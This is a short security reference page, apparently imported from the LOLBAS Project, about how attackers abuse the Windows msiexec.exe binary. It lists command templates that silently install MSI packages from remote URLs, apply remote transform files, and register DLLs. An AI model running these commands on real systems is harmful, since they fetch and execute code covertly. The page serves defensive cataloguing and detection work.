---
title: "Msiexec.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Msiexec.exe

Used by Windows to execute msi files

## How attackers use it
- **Execute** (T1218.007): Installs the target .MSI file silently.
  `msiexec /quiet /i {PATH:.msi}`
- **Execute** (T1218.007): Installs the target remote & renamed .MSI file silently.
  `msiexec /q /i {REMOTEURL}`
- **Execute** (T1218.007): Calls DllRegisterServer to register the target DLL.
  `msiexec /y {PATH_ABSOLUTE:.dll}`
- **Execute** (T1218.007): Calls DllUnregisterServer to un-register the target DLL.
  `msiexec /z {PATH_ABSOLUTE:.dll}`
- **Execute** (T1218.007): Installs the target .MSI file from a remote URL, the file can be signed by vendor. Additional to the file a transformation file will be used, which can contains malicious code or binaries. The /qb will skip user input.
  `msiexec /i {PATH_ABSOLUTE:.msi} TRANSFORMS="{REMOTEURL:.mst}" /qb`

## Normal locations
- `C:\Windows\System32\msiexec.exe`
- `C:\Windows\SysWOW64\msiexec.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
